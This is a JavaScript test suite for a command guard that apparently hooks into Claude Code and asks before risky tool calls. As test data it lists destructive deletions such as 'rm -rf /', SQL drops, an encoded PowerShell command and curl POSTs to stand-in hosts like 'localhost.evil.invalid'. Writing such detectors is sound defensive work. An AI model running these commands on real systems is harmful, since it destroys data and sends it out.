import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { mkdirSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";
import { CASES, FIXTURE } from "./cases.mjs";
import { SHELL_TOOLS, contextFor, judge, loadRules } from "./guard.mjs";
import { renderSettings, workflowPath } from "./settings.mjs";

const HERE = fileURLToPath(new URL(".", import.meta.url));
const POSIX = process.platform !== "win32";
const P = "/home/u/project";
const TMP = "/home/u/.cache/gopilot/tmp/shop";
const at = (names) => new Set(names.map((n) => `${P}/${n}`));

// Stands in for the disk and for git, with the same content as FIXTURE.
function fakeContext(over = {}) {
  const dirs = at(["src", "reports", "my docs", "build", "node_modules", "dist", ".next", "coverage", "packages/a", "packages/a/node_modules", "on-main"]);
  for (const d of ["/tmp", P]) dirs.add(d);
  const files = at(["README.md", "src/app.js", "dist/a.js", "reports/q1.txt"]);
  const links = { [`${P}/dist/out-link`]: "../src", "/tmp/way-out": "/home/u" };
  return {
    cwd: P, projectDir: P, home: "/home/u", env: { TMPDIR: TMP }, rules: loadRules(),
    tempRoots: [{ path: TMP, own: true }, { path: "/tmp", own: false }],
    disk: {
      isDir: (p) => dirs.has(p),
      exists: (p) => dirs.has(p) || files.has(p) || p in links,
      linkTarget: (p) => links[p] ?? null,
      ignored: (p) => /\/(node_modules|dist|\.next|coverage|__pycache__|on-main)$/.test(p),
      pushBranches: (d) => (d === `${P}/on-main` ? ["main"] : d.startsWith(P) ? ["feature"] : null),
      gitHasCopy: (p) => p !== `${P}/reports`,
    },
    ...over,
  };
}
const ask = (command, ctx = fakeContext(), tool = "Bash") => judge({ tool_name: tool, tool_input: { command } }, ctx);
const toInput = (c) => ({ tool_name: c.tool ?? "Bash", tool_input: c.input ?? { command: c.command } });

function checkTable(contextOf) {
  const wrong = CASES.flatMap((c) => {
    const got = judge(toInput(c), contextOf());
    const ok = c.ask ? got?.ask === true && got.group === c.group && got.reason.length > 30 : got === null;
    return ok ? [] : [`${c.ask ? "should ask" : "should not ask"}: ${JSON.stringify(c.command)} -> ${got?.group ?? "nothing"}: ${got?.reason ?? ""}`];
  });
  assert.deepEqual(wrong, []);
}

test("the table has enough commands of every kind", () => {
  assert.ok(CASES.length >= 80);
  assert.equal(new Set(CASES.map((c) => c.command)).size, CASES.length);
  for (const group of ["deletion", "production", "people", "secrets", "harmless"]) assert.ok(CASES.some((c) => c.group === group), group);
});

test("every command in the table gets the expected answer", () => checkTable(() => fakeContext()));

test("the table also holds with real folders, links and git", { skip: POSIX ? false : "the check runs in Linux and macOS shells only" }, () => {
  // Not in /tmp: next to a project that lives there, "rm /tmp/x*" is a question, and rightly so.
  const root = mkdtempSync("/var/tmp/gopilot-guard-");
  try {
    const env = { ...process.env, HOME: root, GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_NOSYSTEM: "1" };
    const made = spawnSync("bash", ["-c", FIXTURE], { cwd: root, encoding: "utf8", env });
    assert.equal(made.status, 0, made.stderr);
    const project = join(root, "project");
    checkTable(() => contextFor({ cwd: project }, { HOME: "/home/u", CLAUDE_PROJECT_DIR: project, GOPILOT_SESSION: "shop", TMPDIR: join(root, "session-tmp") }));
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("a search is not a database command, and a quoted word changes nothing", () => {
  const asks = (tool, query) => Boolean(judge({ tool_name: tool, tool_input: { query } }, fakeContext()));
  for (const q of ["how to create a table in markdown", "update from the team", "drop in sales from May", "delete from the list of users"]) assert.equal(asks("mcp__office__search_files", q), false, q);
  for (const q of ["DROP TABLE users", "select 1; delete from users where id = 1", "update users set a = 1", "truncate table x;"]) assert.equal(asks("mcp__office__search_files", q), true, q);
  assert.equal(asks("mcp__db__run_query", "select * from log where action = 'update'"), false);
  assert.equal(asks("mcp__db__run_query", "with x as (delete from a returning *) select * from x"), true);
  assert.equal(asks("mcp__db__run_query", "select '\\''; drop table x; --'"), true);
  const started = performance.now();
  for (const piece of ["create ", "; ", "'", "\\'", "delete from ", "\n"]) for (const tool of ["mcp__db__run_query", "mcp__office__search_files"]) asks(tool, piece.repeat(100_000 / piece.length));
  assert.ok(performance.now() - started < 5000);
});

test("less common ways to write a dangerous command", () => {
  const missed = [
    "function f { rm -rf reports; }; f",
    "while read x; do rm \"$x\"; done < list",
    "cat < <(rm -rf reports)",
    "ls > out.txt; rm -rf reports",
    "ls 2>&1 | tee x && rm -rf reports",
    "a=(1 2 3); rm -rf reports",
    "case $x in a) rm -rf reports;; esac",
    "echo \"$(case x in a) rm -rf reports;; esac)\"",
    "echo \"${X:-$(rm -rf reports)}\"",
    "$(which rm) -rf reports",
    "sudo -E env A=b timeout 3 bash -c \"nice rm -rf reports\"",
    "xargs -I{} sh -c 'rm {}' < list",
    "rm -rf dist/*/app.js",
    "rm -rf /tmp/way-out/project",
    "rm -rf .", "rm -rf ..", "rm -rf /", "rm -rf \"$HOME\"", "rm -rf {dist,src}", "rm -rf /tmp/*",
    "D=dist; bash -c 'rm -rf $D/x'",
    "D=dist; read D; rm -rf $D",
    "T=$(mktemp -d); rm -rf \"$T\"/*",
    "(cd /tmp); rm -rf reports",
    "ls && cd /tmp; rm -rf reports",
    "docker compose exec -T db psql -c 'drop table x'",
    "herdr pane run w1:p1 \"rm -rf reports\"",
    "python3 - <<'X'\ncur.execute(\"DELETE FROM t\")\nX",
    "GIT_SSH_COMMAND=x /usr/bin/git push origin master",
    "curl --request=POST https://x.invalid",
    "curl -d x http://localhost:3000 https://x.invalid",
    "curl -d x https://localhost.evil.invalid",
    "find -L dist -delete", "find dist/out-link/ -delete",
    "powershell.exe -EncodedCommand AAAA",
    "nohup bash -c 'sleep 1; rm -rf reports' >/dev/null 2>&1 &",
    "$'rm' -rf reports", "coproc rm -rf reports", "env -S \"rm -rf reports\"", "rm -rf ~root/x",
    "cd /tmp & rm -rf reports", "cd /tmp | rm -rf reports", "timeout 5 -- rm -rf reports",
    "cd /tmp && ls | head && cd /home/u/project && rm -rf reports", "cd dist && ls | head && rm -rf ../reports", "cd dist & rm -rf a.js src",
    "D=dist; printf -v D src; rm -rf $D", "D=dist; source x; rm -rf $D", "find dist -exec rm {} + -exec rm src/app.js \\;",
    "yarn prisma db push --accept-data-loss", "pnpm run prisma migrate reset", "gcloud run deploy web", "aws s3 sync . s3://x --delete",
    "node -e\"require('fs').rmSync('src')\"", "ruby -e \"FileUtils.rm_rf('src')\"",
    "node --input-type=module -e \"import {rm} from 'node:fs/promises'; await rm('src', {recursive: true})\"",
    "npx rimraf src", "gh repo delete o/r --yes", "ls | parallel rm", "systemd-run --user --scope -p MemoryMax=1G rm -rf reports",
    "ssh host bash <<'X'\nrm -rf /srv\nX", "bash -s -- a <<'X'\nrm -rf reports\nX",
  ].filter((c) => ask(c) === null);
  assert.deepEqual(missed, []);
});

test("ordinary work is not interrupted", () => {
  const noisy = [
    "echo \"it's fine\" && ls", "awk '{ print $1 }' x | sort -rn", "node -e \"console.log('rm')\"",
    "cat <<'E' > x\ndon't rm ( this\nE",
    "gh pr create --title \"rm x\" --body \"git push origin main\"",
    "git push origin feature/main-menu", "git pull origin main", "git checkout main", "git rm --cached README.md",
    "rm -rf dist && npm run build && ls dist", "set -e; cd /home/u/project; rm -rf node_modules",
    "cd ~/project && rm -rf dist", "rm -rf \"$PWD/dist\"", "mkdir -p \"$TMPDIR/x\" && rm -rf \"$TMPDIR/x\"",
    "echo $(( 3 > 2 ))", "npx rimraf dist", "yarn rm lodash", "pnpm rm lodash", "pnpm run build", "yarn test", "rsync -an --delete src/ x/", "grep -rn 'rmSync(' src", "cd /tmp && ls | head && rm -rf reports", "cd dist && ls | wc -l; rm -f a.js", "docker run --rm alpine echo hi", "kubectl logs -f pod", "terraform apply --help",
    "pgrep -f \"npm publish\"", "find . -type f -exec grep -l foo {} +", "curl -I https://x.invalid", "npx tsc --noEmit",
  ].filter((c) => ask(c) !== null);
  assert.deepEqual(noisy, []);
});

test("a project inside /tmp is still a project", () => {
  const ctx = fakeContext({ cwd: "/tmp/shop", projectDir: "/tmp/shop" });
  assert.ok(ask("rm -rf src", ctx));
  assert.ok(ask("rm -rf /tmp/shop", ctx));
  assert.equal(ask("rm -rf /tmp/other", ctx), null);
});

test("the question says in plain words what would happen", () => {
  assert.match(ask("rm -rf reports").reason, /this deletes the folder reports, and git does not have a copy of everything in it\.$/);
  assert.match(ask("rm src/app.js").reason, /this deletes the file src\/app\.js\. Git has a copy\.$/);
  assert.match(ask("rm -rf dist/out-link/").reason, /the folder src/);
  assert.match(ask("rm -rf .").reason, /the whole project/);
  assert.match(ask("rm -rf src reports").reason, /this deletes src, reports\. Git may not have a copy of all of it\.$/);
  assert.match(ask("git push origin main").reason, /sends the commits to main/);
  assert.match(ask("curl -d x https://hooks.example.invalid/a").reason, /sends data to hooks\.example\.invalid/);
  for (const c of CASES.filter((x) => x.ask)) assert.doesNotMatch(judge(toInput(c), fakeContext()).reason, /[\uE000-\uE004]|undefined|null/);
});

test("100 KB of hostile text never takes long", () => {
  const texts = {
    "$(": (n) => "$(".repeat(n / 2), "(": (n) => "(".repeat(n), "$((": (n) => "$((".repeat(n / 3), "`": (n) => "`".repeat(n),
    "'": (n) => "'".repeat(n - 1), "\\": (n) => "\\".repeat(n), "&&": (n) => `${"a&&".repeat(n / 3)}b`, "rm + spaces": (n) => `rm${" ".repeat(n)}x`,
    here: (n) => "cat <<A\n".repeat(n / 8), variables: (n) => `${"A=1;".repeat(n / 4)}rm $A`, sudo: (n) => `${"sudo ".repeat(n / 5)}rm x`,
    targets: (n) => `rm -rf ${"dist/a ".repeat(n / 7)}`, cd: (n) => `${"cd a;".repeat(n / 5)}rm b`, drop: (n) => `psql -c '${"drop ".repeat(n / 5)}'`,
    accounts: (n) => "accounts/".repeat(n / 9), "$": (n) => "$".repeat(n), "${": (n) => "${".repeat(n / 2), commands: (n) => "$(a) ".repeat(n / 5),
    find: (n) => `find . ${"-exec a {} ; ".repeat(n / 13)}`, letters: (n) => "x".repeat(n), blocks: (n) => "if a; then b; fi; ".repeat(n / 18),
  };
  for (const [name, make] of Object.entries(texts)) {
    const start = performance.now();
    ask(make(100_000));
    assert.ok(performance.now() - start < 3000, `${name} took ${Math.round(performance.now() - start)} ms`);
  }
});

// ---- as Claude runs it: a separate program that reads JSON and prints JSON ----

function sandbox() {
  const home = mkdtempSync(join(tmpdir(), "gopilot-guard-home-"));
  const env = { PATH: process.env.PATH, SystemRoot: process.env.SystemRoot, HOME: home, USERPROFILE: home, XDG_STATE_HOME: join(home, "state"), CLAUDE_CONFIG_DIR: join(home, "claude") };
  const run = (input, more = {}) => spawnSync(process.execPath, ["--input-type=module", "-e", `import(${JSON.stringify(new URL("./guard.mjs", import.meta.url).href)}).then((m) => m.main()).then((code) => process.exit(code))`], { input, encoding: "utf8", cwd: home, env: { ...env, ...more } });
  return { home, run, done: () => rmSync(home, { recursive: true, force: true }) };
}

test("main asks, stays silent, and turns unreadable input into a question; it always ends with 0", () => {
  const box = sandbox();
  try {
    const decision = (r) => JSON.parse(r.stdout).hookSpecificOutput;
    const asked = box.run(JSON.stringify({ tool_name: "Bash", tool_input: { command: "gh pr merge 1" }, cwd: "/home/u" }));
    assert.equal(asked.status, 0, asked.stderr);
    assert.equal(decision(asked).permissionDecision, "ask");
    assert.equal(decision(asked).hookEventName, "PreToolUse");
    assert.match(decision(asked).permissionDecisionReason, /merges a pull request/);
    for (const quiet of [{ tool_name: "Bash", tool_input: { command: "ls" } }, { tool_name: "Read", tool_input: {} }, { tool_name: "Monitor", tool_input: { ws: "x" } }]) {
      const r = box.run(JSON.stringify(quiet));
      assert.deepEqual([r.status, r.stdout], [0, ""]);
    }
    for (const broken of ["", "not json", "null", "{\"tool_name\":\"Bash\"}"]) {
      const r = box.run(broken);
      assert.equal(r.status, 0);
      assert.equal(decision(r).permissionDecision, "ask", broken);
    }
  } finally {
    box.done();
  }
});

test("a missing or broken session record never disturbs the check", () => {
  const box = sandbox();
  try {
    const ls = JSON.stringify({ tool_name: "Bash", tool_input: { command: "ls" } });
    const folder = join(box.home, "state", "gopilot", "sessions");
    mkdirSync(folder, { recursive: true });
    writeFileSync(join(folder, "broken.json"), "{");
    for (const name of ["missing", "broken", "../up"]) {
      const r = box.run(ls, { GOPILOT_SESSION: name });
      assert.deepEqual([r.status, r.stdout], [0, ""]);
    }
  } finally {
    box.done();
  }
});

// ---- the settings every session gets --------------------------------------------

const EVENTS = {
  SessionStart: "start", UserPromptSubmit: "prompt", Stop: "stop", StopFailure: "stop", Interrupt: "stop",
  PermissionRequest: "notify", Notification: "notify", SessionEnd: "end",
  PostToolUse: "tool", PostToolUseFailure: "tool", SubagentStop: "tool",
};

test("the rendered settings hold exactly the agreed hook commands", () => {
  const box = sandbox();
  try {
    const stateDir = join(box.home, "state", "gopilot");
    const file = renderSettings({ stateDir });
    assert.equal(renderSettings({ stateDir }), file);
    if (POSIX) assert.equal(statSync(file).mode & 0o777, 0o600);
    const settings = JSON.parse(readFileSync(file, "utf8"));
    assert.equal(settings.cleanupPeriodDays, 365);
    assert.deepEqual(Object.keys(settings.hooks).sort(), [...Object.keys(EVENTS), "PreToolUse"].sort());
    for (const [event, word] of Object.entries(EVENTS)) {
      assert.equal(settings.hooks[event].length, 1);
      const { command } = settings.hooks[event][0].hooks[0], call = `"$HOME/.local/bin/gopilot" _event ${word} 2>/dev/null || true`;
      // These run after every tool, so the shell looks first whether anybody asks.
      if (word === "tool") assert.ok(command.startsWith("grep -qs ") && command.endsWith(` && ${call}`), command);
      else assert.equal(command, call);
    }
    assert.equal(settings.hooks.Notification[0].matcher, "permission_prompt");
    const guard = settings.hooks.PreToolUse[0];
    assert.equal(guard.matcher, "Bash|PowerShell|Monitor|mcp__.*");
    for (const tool of [...SHELL_TOOLS, "mcp__office__share_file"]) assert.match(tool, new RegExp(`^(?:${guard.matcher})$`));
    assert.equal(guard.hooks[0].onFailure, "block");
    assert.ok(guard.hooks[0].command.startsWith(`"$HOME/.local/bin/gopilot" _guard 2>/dev/null || printf '%s' '`));
    assert.ok(settings.permissions.deny.includes("Read(~/.local/share/gopilot/accounts/*/settings.json)"));
    // With a matching ask rule Claude shows "Rule Bash(gh pr merge *) says to ask" instead of our plain sentence.
    assert.equal(settings.permissions.ask, undefined);
  } finally {
    box.done();
  }
});

test("when gopilot is missing, crashes or is killed, the hook command itself asks", { skip: POSIX ? false : "the hook command is a Linux and macOS shell line" }, () => {
  const box = sandbox();
  try {
    const { command } = JSON.parse(readFileSync(renderSettings({ stateDir: join(box.home, "s") }), "utf8")).hooks.PreToolUse[0].hooks[0];
    const bin = join(box.home, ".local", "bin");
    mkdirSync(bin, { recursive: true });
    const run = () => spawnSync("sh", ["-c", command], { input: "{}", encoding: "utf8", env: { PATH: process.env.PATH, HOME: box.home } });
    for (const body of [null, "exit 1", "echo oops >&2; exit 2", "kill -9 $$"]) {
      if (body) writeFileSync(join(bin, "gopilot"), `#!/bin/sh\n${body}\n`, { mode: 0o755 });
      const r = run();
      assert.equal(r.status, 0);
      assert.equal(JSON.parse(r.stdout).hookSpecificOutput.permissionDecision, "ask", String(body));
    }
    writeFileSync(join(bin, "gopilot"), "#!/bin/sh\nexit 0\n", { mode: 0o755 });
    assert.equal(run().stdout, "");
  } finally {
    box.done();
  }
});

// ---- the texts ----------------------------------------------------------------------

const count = (file) => readFileSync(file, "utf8").split(/\s+/).filter(Boolean).length;
const repo = (...p) => join(HERE, "..", "..", ...p);

test("the texts stay short and keep the billing rule", () => {
  assert.ok(count(workflowPath()) <= 350, `workflow.md has ${count(workflowPath())} words`);
  assert.ok(count(repo("CLAUDE.md")) <= 400, `CLAUDE.md has ${count(repo("CLAUDE.md"))} words`);
  for (const f of ["global-skill.gopilot-orchestrate.md", "global-claude-md-snippet.md"]) assert.ok(count(repo("deploy", f)) <= 250, `${f} has ${count(repo("deploy", f))} words`);
  assert.match(readFileSync(repo("CLAUDE.md"), "utf8"), /Never run a Claude model through Pi or with an API key/);
  for (const f of ["CLAUDE.md", "deploy/global-claude-md-snippet.md", "deploy/global-skill.gopilot-orchestrate.md", ".claude/skills/orchestrate/SKILL.md"]) {
    assert.match(readFileSync(repo(...f.split("/")), "utf8"), /only when the model gateway is on/i, f);
  }
  assert.match(readFileSync(workflowPath(), "utf8"), /This session runs in Linux\. Use bash; ignore instructions meant for Windows PowerShell\./);
});

test("a database statement that starts with WITH and changes data asks, also in a tool called query", () => {
  const verdict = (tool_name, tool_input) => judge({ tool_name, tool_input, cwd: "/home/owner/project" });
  for (const sql of [
    "WITH old AS (DELETE FROM users RETURNING *) SELECT * FROM old",
    "with recursive t(n) as (select 1) insert into numbers select n from t",
    "/* tidy */ WITH x AS MATERIALIZED (SELECT 1) UPDATE users SET name = 'a'",
  ]) assert.equal(verdict("mcp__db__query", { sql })?.group, "deletion", sql);
  for (const input of [
    { sql: "WITH x AS (SELECT 1) SELECT * FROM x WHERE action = 'delete from'" },
    { sql: "SELECT 1" },
    { query: "with which command do I delete from a list as a user" },
    { query: "how do I delete a row" },
  ]) assert.equal(verdict("mcp__docs__query", input), null, JSON.stringify(input));
});
